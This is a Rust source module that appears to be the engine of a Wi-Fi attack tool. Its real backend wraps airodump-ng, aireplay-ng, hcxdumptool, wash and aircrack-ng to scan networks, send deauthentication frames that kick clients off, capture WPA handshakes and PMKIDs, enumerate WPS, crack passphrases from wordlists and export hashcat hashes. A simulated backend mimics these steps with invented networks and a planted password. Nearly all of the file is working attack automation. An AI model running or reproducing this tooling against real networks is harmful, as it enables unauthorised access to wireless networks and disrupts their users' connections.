//! The engine: everything that touches the radio.
//!
//! `Real` runs the actual tools. `Sim` produces the same shapes with no radio
//! so the flow can be walked on a machine without one; every simulated action
//! says so in the log and on screen.

use std::fs;
use std::io::{BufRead, BufReader};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::mpsc::{channel, Receiver, Sender};
use std::thread;
use std::time::{Duration, Instant};

use crate::capture::Pmf;
use crate::model::{Ap, Client, WpsRow};
use crate::parse;

pub enum JobEvent {
    Line(String),
    Done(Result<String, String>),
}

pub struct Job {
    rx: Option<Receiver<JobEvent>>,
    pub lines: Vec<String>,
    pub result: Option<Result<String, String>>,
    pub started: Instant,
}

impl Job {
    pub fn spawn<F>(f: F) -> Job
    where
        F: FnOnce(Sender<JobEvent>) -> Result<String, String> + Send + 'static,
    {
        let (tx, rx) = channel();
        thread::spawn(move || {
            let outcome = f(tx.clone());
            let _ = tx.send(JobEvent::Done(outcome));
        });
        Job { rx: Some(rx), lines: Vec::new(), result: None, started: Instant::now() }
    }

    pub fn poll(&mut self) {
        let mut finished = false;
        if let Some(rx) = self.rx.as_ref() {
            loop {
                match rx.try_recv() {
                    Ok(JobEvent::Line(line)) => {
                        if self.lines.len() < 500 {
                            self.lines.push(line);
                        }
                    }
                    Ok(JobEvent::Done(result)) => {
                        self.result = Some(result);
                        finished = true;
                        break;
                    }
                    Err(_) => break,
                }
            }
        }
        if finished {
            self.rx = None;
        }
    }

    pub fn running(&self) -> bool {
        self.result.is_none()
    }

    pub fn text(&self) -> String {
        self.lines.join("\n")
    }

    pub fn tail(&self, n: usize) -> Vec<String> {
        let len = self.lines.len();
        self.lines[len.saturating_sub(n)..].to_vec()
    }
}

fn stream(cmd: &mut Command, tx: &Sender<JobEvent>) -> Result<Child, String> {
    cmd.stdout(Stdio::piped()).stderr(Stdio::piped()).stdin(Stdio::null());
    let program = format!("{:?}", cmd.get_program());
    let mut child = cmd.spawn().map_err(|e| format!("could not start {program}: {e}"))?;
    if let Some(out) = child.stdout.take() {
        let tx = tx.clone();
        thread::spawn(move || {
            for line in BufReader::new(out).lines().map_while(Result::ok) {
                let _ = tx.send(JobEvent::Line(line));
            }
        });
    }
    if let Some(err) = child.stderr.take() {
        let tx = tx.clone();
        thread::spawn(move || {
            for line in BufReader::new(err).lines().map_while(Result::ok) {
                let _ = tx.send(JobEvent::Line(line));
            }
        });
    }
    Ok(child)
}

fn csv_path(prefix: &Path) -> PathBuf {
    PathBuf::from(format!("{}-01.csv", prefix.display()))
}

fn cap_path(prefix: &Path) -> PathBuf {
    PathBuf::from(format!("{}-01.cap", prefix.display()))
}

struct ScanProc {
    child: Child,
    prefix: PathBuf,
    log: PathBuf,
}

/// Last lines of the tool's own output, so a failure can be read later.
fn tail_of(path: &Path, lines: usize) -> String {
    let text = fs::read_to_string(path).unwrap_or_default();
    let all: Vec<&str> = text.lines().filter(|l| !l.trim().is_empty()).collect();
    let start = all.len().saturating_sub(lines);
    all[start..].join(" | ")
}

impl ScanProc {
    fn stop(mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

pub struct Real {
    clients: Vec<Client>,
    scan: Option<ScanProc>,
    capture: Option<ScanProc>,
    last_check: Option<Instant>,
    handshakes: u32,
    packets: u64,
}

impl Real {
    pub fn new() -> Self {
        Real { clients: Vec::new(), scan: None, capture: None, last_check: None, handshakes: 0, packets: 0 }
    }

    pub fn start_scan(&mut self, iface: &str, channel: Option<u16>, dir: &Path) -> Result<(), String> {
        self.stop_scan();
        let folder = dir.join("scan");
        fs::create_dir_all(&folder).map_err(|e| e.to_string())?;
        let prefix = folder.join("scan");
        let log = folder.join("airodump.log");
        let mut cmd = Command::new("airodump-ng");
        cmd.arg("-i").arg(iface).arg("-w").arg(&prefix).args(["--output-format", "csv,pcap", "--write-interval", "1"]);
        if let Some(ch) = channel {
            cmd.arg("-c").arg(ch.to_string());
        }
        let handle = fs::File::create(&log).map_err(|e| e.to_string())?;
        let handle2 = handle.try_clone().map_err(|e| e.to_string())?;
        cmd.stdout(Stdio::from(handle)).stderr(Stdio::from(handle2)).stdin(Stdio::null());
        let child = cmd.spawn().map_err(|e| format!("could not start airodump-ng: {e}"))?;
        self.scan = Some(ScanProc { child, prefix, log });
        Ok(())
    }

    pub fn poll_scan(&mut self) -> Vec<Ap> {
        if let Some(proc) = &self.scan {
            if let Ok(text) = fs::read_to_string(csv_path(&proc.prefix)) {
                let (aps, clients) = parse::parse_airodump_csv(&text);
                self.clients = clients;
                return aps;
            }
        }
        Vec::new()
    }

    pub fn clients(&self) -> Vec<Client> {
        self.clients.clone()
    }

    pub fn stop_scan(&mut self) {
        if let Some(proc) = self.scan.take() {
            proc.stop();
        }
    }

    /// Some(why) when airodump-ng has already exited.
    pub fn scan_exit(&mut self) -> Option<String> {
        let proc = self.scan.as_mut()?;
        match proc.child.try_wait() {
            Ok(Some(status)) => {
                let tail = tail_of(&proc.log, 3);
                Some(format!("airodump-ng exited ({status}){}{tail}", if tail.is_empty() { "" } else { ": " }))
            }
            _ => None,
        }
    }

    pub fn capture_exit(&mut self) -> Option<String> {
        let proc = self.capture.as_mut()?;
        match proc.child.try_wait() {
            Ok(Some(status)) => {
                let tail = tail_of(&proc.log, 3);
                Some(format!("airodump-ng capture exited ({status}){}{tail}", if tail.is_empty() { "" } else { ": " }))
            }
            _ => None,
        }
    }

    pub fn start_capture(&mut self, iface: &str, bssid: &str, channel: u16, dir: &Path) -> Result<(), String> {
        self.stop_capture();
        let folder = dir.join("captures");
        fs::create_dir_all(&folder).map_err(|e| e.to_string())?;
        let prefix = folder.join("handshake");
        let log = folder.join("airodump.log");
        let mut cmd = Command::new("airodump-ng");
        cmd.arg("-i")
            .arg(iface)
            .arg("-w")
            .arg(&prefix)
            .args(["--output-format", "csv,pcap", "--write-interval", "1"])
            .arg("--bssid")
            .arg(bssid)
            .arg("-c")
            .arg(channel.to_string());
        let handle = fs::File::create(&log).map_err(|e| e.to_string())?;
        let handle2 = handle.try_clone().map_err(|e| e.to_string())?;
        cmd.stdout(Stdio::from(handle)).stderr(Stdio::from(handle2)).stdin(Stdio::null());
        let child = cmd.spawn().map_err(|e| format!("could not start airodump-ng: {e}"))?;
        self.capture = Some(ScanProc { child, prefix, log });
        self.handshakes = 0;
        self.packets = 0;
        self.last_check = None;
        Ok(())
    }

    /// (packets seen, handshakes captured). aircrack-ng on the capture file is
    /// the check, run at most every two seconds.
    pub fn poll_capture(&mut self) -> (u64, u32) {
        let due = self.last_check.map(|t| t.elapsed() > Duration::from_secs(2)).unwrap_or(true);
        if due {
            if let Some(proc) = &self.capture {
                self.last_check = Some(Instant::now());
                let path = cap_path(&proc.prefix);
                if path.exists() {
                    if let Ok(out) = Command::new("aircrack-ng").arg(&path).output() {
                        let text = format!(
                            "{}{}",
                            String::from_utf8_lossy(&out.stdout),
                            String::from_utf8_lossy(&out.stderr)
                        );
                        self.handshakes = parse::parse_handshakes(&text);
                        if let Some(p) = parse::parse_packets(&text) {
                            self.packets = p;
                        }
                    }
                }
            }
        }
        (self.packets, self.handshakes)
    }

    pub fn stop_capture(&mut self) {
        if let Some(proc) = self.capture.take() {
            proc.stop();
        }
    }

    pub fn deauth(&mut self, iface: &str, bssid: &str, ssid: &str, client: Option<String>, frames: u32) -> Job {
        let mut cmd = Command::new("aireplay-ng");
        cmd.arg("--deauth")
            .arg(frames.to_string())
            .arg("-a")
            .arg(bssid)
            .arg("-e")
            .arg(ssid);
        if let Some(c) = client {
            cmd.arg("-c").arg(c);
        }
        cmd.arg(iface);
        Job::spawn(move |tx| {
            let mut child = stream(&mut cmd, &tx)?;
            let status = child.wait().map_err(|e| e.to_string())?;
            Ok(format!("aireplay-ng finished ({status})"))
        })
    }

    pub fn pmkid(&self, iface: &str, dir: &Path) -> Job {
        let folder = dir.join("captures");
        let dump = folder.join("pmkid.pcapng");
        let hash = folder.join("pmkid.22000");
        let iface = iface.to_string();
        Job::spawn(move |tx| {
            let _ = fs::create_dir_all(&folder);
            let mut dump_cmd = Command::new("timeout");
            dump_cmd.args(["60", "hcxdumptool", "-i", &iface, "-w"]).arg(&dump).arg("--enable_status=1");
            let mut child = stream(&mut dump_cmd, &tx)?;
            let _ = child.wait();
            if !dump.exists() {
                return Err("hcxdumptool wrote nothing".to_string());
            }
            let mut conv = Command::new("hcxpcapngtool");
            conv.arg("-o").arg(&hash).arg(&dump);
            let mut child = stream(&mut conv, &tx)?;
            let _ = child.wait();
            let text = fs::read_to_string(&hash).unwrap_or_default();
            let lines = text.lines().count();
            if lines > 0 {
                Ok(format!("PMKID written to {}", hash.display()))
            } else {
                Err("no PMKID in 60 s".to_string())
            }
        })
    }

    pub fn wps(&self, iface: &str) -> Job {
        let iface = iface.to_string();
        Job::spawn(move |tx| {
            let mut cmd = Command::new("timeout");
            cmd.args(["25", "wash", "-i", &iface]);
            let mut child = stream(&mut cmd, &tx)?;
            let _ = child.wait();
            Ok("wash finished".to_string())
        })
    }

    pub fn crack(&self, cap: &Path, bssid: &str, list: &Path) -> Job {
        let mut cmd = Command::new("aircrack-ng");
        cmd.arg("-b").arg(bssid).arg("-w").arg(list).arg(cap);
        Job::spawn(move |tx| {
            let mut child = stream(&mut cmd, &tx)?;
            let status = child.wait().map_err(|e| e.to_string())?;
            Ok(format!("aircrack-ng finished ({status})"))
        })
    }

    pub fn export_hashcat(&self, cap: &Path, out: &Path) -> Job {
        let cap = cap.to_path_buf();
        let out = out.to_path_buf();
        Job::spawn(move |tx| {
            let mut cmd = Command::new("hcxpcapngtool");
            cmd.arg("-o").arg(&out).arg(&cap);
            let mut child = stream(&mut cmd, &tx)?;
            let _ = child.wait();
            if out.exists() {
                Ok(format!("hashcat 22000 written to {}", out.display()))
            } else {
                Err("hcxpcapngtool wrote nothing".to_string())
            }
        })
    }
}

pub struct Sim {
    aps: Vec<Ap>,
    clients: Vec<Client>,
    deauth_at: Option<Instant>,
    pmf_on_bssid: String,
    scan_start: Option<Instant>,
    capture_start: Option<Instant>,
    packets: u64,
    handshakes: u32,
    pub password: String,
}

impl Sim {
    pub fn new() -> Self {
        let ap = |bssid: &str, ssid: &str, ch: u16, privacy: &str, cipher: &str, auth: &str, signal: i32, clients: usize| Ap {
            bssid: bssid.to_string(),
            ssid: ssid.to_string(),
            channel: ch,
            privacy: privacy.to_string(),
            cipher: cipher.to_string(),
            auth: auth.to_string(),
            signal,
            beacons: 0,
            clients,
            pmf: Pmf::Unknown,
        };
        Sim {
            aps: vec![
                ap("5C:A6:E6:1B:22:0A", "Ahmed_Home", 6, "WPA2", "CCMP", "PSK", -42, 3),
                ap("D8:32:14:AA:BB:CC", "WE_A1B2C3", 11, "WPA2", "CCMP", "PSK", -58, 1),
                ap("A0:BD:1D:4F:21:9E", "Vodafone-4F21", 1, "WPA2 WPA3", "CCMP", "SAE PSK", -66, 0),
                ap("3C:37:12:9C:7D:44", "Orange-9C7D", 9, "WPA2", "CCMP", "PSK", -71, 2),
                ap("00:1D:AA:2F:8A:11", "TE-Data_2F8A", 3, "WPA", "TKIP", "PSK", -77, 0),
                ap("F8:1A:67:5E:10:33", "Etisalat-5E10", 13, "WPA2", "CCMP", "PSK", -80, 0),
                ap("84:16:F9:33:07:2B", "Cafe_Nile_Free", 6, "OPN", "", "", -83, 4),
                ap("9C:5C:8E:71:44:12", "Ahmed-iPhone", 44, "WPA2", "CCMP", "PSK", -70, 1),
                ap("B4:0F:3B:71:9C:02", "Ahmed_Home", 1, "OPN", "", "", -74, 0),
            ],
            clients: vec![
                Client { mac: "F0:18:98:11:22:33".into(), bssid: "5C:A6:E6:1B:22:0A".into(), frames: 412 },
                Client { mac: "F0:18:98:11:22:44".into(), bssid: "5C:A6:E6:1B:22:0A".into(), frames: 37 },
                Client { mac: "7C:D9:5C:AA:01:02".into(), bssid: "D8:32:14:AA:BB:CC".into(), frames: 88 },
                Client { mac: "3C:2E:FF:04:05:06".into(), bssid: "3C:37:12:9C:7D:44".into(), frames: 21 },
            ],
            deauth_at: None,
            pmf_on_bssid: "A0:BD:1D:4F:21:9E".to_string(),
            scan_start: None,
            capture_start: None,
            packets: 0,
            handshakes: 0,
            password: "Ahmed2024".to_string(),
        }
    }

    pub fn start_scan(&mut self, _iface: &str, _channel: Option<u16>, _dir: &Path) -> Result<(), String> {
        for (i, ap) in self.aps.iter_mut().enumerate() {
            ap.pmf = if i == 2 { Pmf::On } else { Pmf::Off };
        }
        self.scan_start = Some(Instant::now());
        Ok(())
    }

    pub fn clients(&self) -> Vec<Client> {
        self.clients.clone()
    }

    pub fn poll_scan(&mut self) -> Vec<Ap> {
        match self.scan_start {
            Some(start) => {
                let elapsed = start.elapsed().as_secs_f32();
                let shown = if elapsed < 0.6 {
                    2
                } else if elapsed < 1.5 {
                    5
                } else {
                    self.aps.len()
                };
                self.aps[..shown].to_vec()
            }
            None => Vec::new(),
        }
    }

    pub fn stop_scan(&mut self) {
        self.scan_start = None;
    }

    pub fn start_capture(&mut self, _iface: &str, _bssid: &str, _channel: u16, _dir: &Path) -> Result<(), String> {
        self.capture_start = Some(Instant::now());
        self.packets = 0;
        self.handshakes = 0;
        Ok(())
    }

    pub fn poll_capture(&mut self) -> (u64, u32) {
        if let Some(start) = self.capture_start {
            let elapsed = start.elapsed().as_secs_f32();
            self.packets = (elapsed * 140.0) as u64;
            let natural = elapsed > 40.0;
            let after_deauth = self.deauth_at.map(|t| t.elapsed().as_secs_f32() > 2.5).unwrap_or(false);
            self.handshakes = if natural || after_deauth { 1 } else { 0 };
        }
        (self.packets, self.handshakes)
    }

    pub fn stop_capture(&mut self) {
        self.capture_start = None;
    }

    pub fn deauth(&mut self, _iface: &str, bssid: &str, _ssid: &str, _client: Option<String>, frames: u32) -> Job {
        let ignored = bssid == self.pmf_on_bssid;
        if !ignored {
            self.deauth_at = Some(Instant::now());
        }
        Job::spawn(move |tx| {
            for i in 1..=frames {
                let _ = tx.send(JobEvent::Line(format!(
                    "Sending {frames} directed DeAuth (code 7). STMAC: [F0:18:98:11:22:33] [{i}| 0 ACKs]"
                )));
                thread::sleep(Duration::from_millis(12));
            }
            if ignored {
                Ok(format!("{frames} frames sent, ignored by the AP (PMF on, simulated)"))
            } else {
                Ok(format!("{frames} frames sent (simulated)"))
            }
        })
    }

    pub fn pmkid(&self, _iface: &str, _dir: &Path) -> Job {
        Job::spawn(move |tx| {
            for step in ["listening on channel 6", "EAPOL from F0:18:98:11:22:33", "PMKID from 5C:A6:E6:1B:22:0A"] {
                let _ = tx.send(JobEvent::Line(step.to_string()));
                thread::sleep(Duration::from_millis(900));
            }
            Ok("PMKID captured (simulated, nothing written)".to_string())
        })
    }

    pub fn wps(&self, _iface: &str) -> Job {
        Job::spawn(move |tx| {
            thread::sleep(Duration::from_millis(900));
            let _ = tx.send(JobEvent::Line(
                "5C:A6:E6:1B:22:0A    6  -42  2.0  No   Atheros   Ahmed_Home".to_string(),
            ));
            let _ = tx.send(JobEvent::Line(
                "D8:32:14:AA:BB:CC   11  -58  1.0  Yes  Realtek   WE_A1B2C3".to_string(),
            ));
            Ok("2 WPS access points (simulated)".to_string())
        })
    }

    pub fn crack(&self, _cap: &Path, _bssid: &str, list: &Path) -> Job {
        let list = list.to_path_buf();
        let password = self.password.clone();
        Job::spawn(move |tx| {
            let total = crate::wordlist::count_lines(&list).max(1);
            let mut hit = None;
            if let Ok(file) = fs::File::open(&list) {
                for line in BufReader::new(file).lines().map_while(Result::ok) {
                    if line.trim() == password {
                        hit = Some(line.trim().to_string());
                        break;
                    }
                }
            }
            let steps = 40;
            for i in 1..=steps {
                let tested = (total as f64 * i as f64 / steps as f64) as u64;
                let _ = tx.send(JobEvent::Line(format!(
                    "    {tested}/{total} keys tested (10000.00 k/s)"
                )));
                thread::sleep(Duration::from_millis(70));
            }
            match hit {
                Some(p) => Ok(format!("KEY FOUND! [ {p} ]")),
                None => Ok("Passphrase not in dictionary".to_string()),
            }
        })
    }

    pub fn export_hashcat(&self, _cap: &Path, out: &Path) -> Job {
        let out = out.to_path_buf();
        Job::spawn(move |tx| {
            let _ = tx.send(JobEvent::Line("hcxpcapngtool: simulated session".to_string()));
            let body = "# shabaka simulated session: no real handshake, placeholder only\n";
            fs::write(&out, body).map_err(|e| e.to_string())?;
            Ok(format!("placeholder written to {}", out.display()))
        })
    }
}

pub enum Engine {
    Real(Real),
    Sim(Sim),
}

impl Engine {
    pub fn new(simulated: bool) -> Engine {
        if simulated {
            Engine::Sim(Sim::new())
        } else {
            Engine::Real(Real::new())
        }
    }
    pub fn simulated(&self) -> bool {
        matches!(self, Engine::Sim(_))
    }
    pub fn start_scan(&mut self, iface: &str, channel: Option<u16>, dir: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_scan(iface, channel, dir),
            Engine::Sim(s) => s.start_scan(iface, channel, dir),
        }
    }
    pub fn poll_scan(&mut self) -> Vec<Ap> {
        match self {
            Engine::Real(r) => r.poll_scan(),
            Engine::Sim(s) => s.poll_scan(),
        }
    }
    pub fn stop_scan(&mut self) {
        match self {
            Engine::Real(r) => r.stop_scan(),
            Engine::Sim(s) => s.stop_scan(),
        }
    }
    pub fn start_capture(&mut self, iface: &str, bssid: &str, channel: u16, dir: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_capture(iface, bssid, channel, dir),
            Engine::Sim(s) => s.start_capture(iface, bssid, channel, dir),
        }
    }
    pub fn poll_capture(&mut self) -> (u64, u32) {
        match self {
            Engine::Real(r) => r.poll_capture(),
            Engine::Sim(s) => s.poll_capture(),
        }
    }
    pub fn stop_capture(&mut self) {
        match self {
            Engine::Real(r) => r.stop_capture(),
            Engine::Sim(s) => s.stop_capture(),
        }
    }
    pub fn deauth(&mut self, iface: &str, bssid: &str, ssid: &str, client: Option<String>, frames: u32) -> Job {
        match self {
            Engine::Real(r) => r.deauth(iface, bssid, ssid, client, frames),
            Engine::Sim(s) => s.deauth(iface, bssid, ssid, client, frames),
        }
    }
    pub fn clients(&self) -> Vec<Client> {
        match self {
            Engine::Real(r) => r.clients(),
            Engine::Sim(s) => s.clients(),
        }
    }
    pub fn scan_exit(&mut self) -> Option<String> {
        match self {
            Engine::Real(r) => r.scan_exit(),
            Engine::Sim(_) => None,
        }
    }
    pub fn capture_exit(&mut self) -> Option<String> {
        match self {
            Engine::Real(r) => r.capture_exit(),
            Engine::Sim(_) => None,
        }
    }
    pub fn pmkid(&self, iface: &str, dir: &Path) -> Job {
        match self {
            Engine::Real(r) => r.pmkid(iface, dir),
            Engine::Sim(s) => s.pmkid(iface, dir),
        }
    }
    pub fn wps(&self, iface: &str) -> Job {
        match self {
            Engine::Real(r) => r.wps(iface),
            Engine::Sim(s) => s.wps(iface),
        }
    }
    pub fn crack(&self, cap: &Path, bssid: &str, list: &Path) -> Job {
        match self {
            Engine::Real(r) => r.crack(cap, bssid, list),
            Engine::Sim(s) => s.crack(cap, bssid, list),
        }
    }
    pub fn export_hashcat(&self, cap: &Path, out: &Path) -> Job {
        match self {
            Engine::Real(r) => r.export_hashcat(cap, out),
            Engine::Sim(s) => s.export_hashcat(cap, out),
        }
    }
    pub fn wps_rows(job: &Job) -> Vec<WpsRow> {
        parse::parse_wash(&job.text())
    }
}
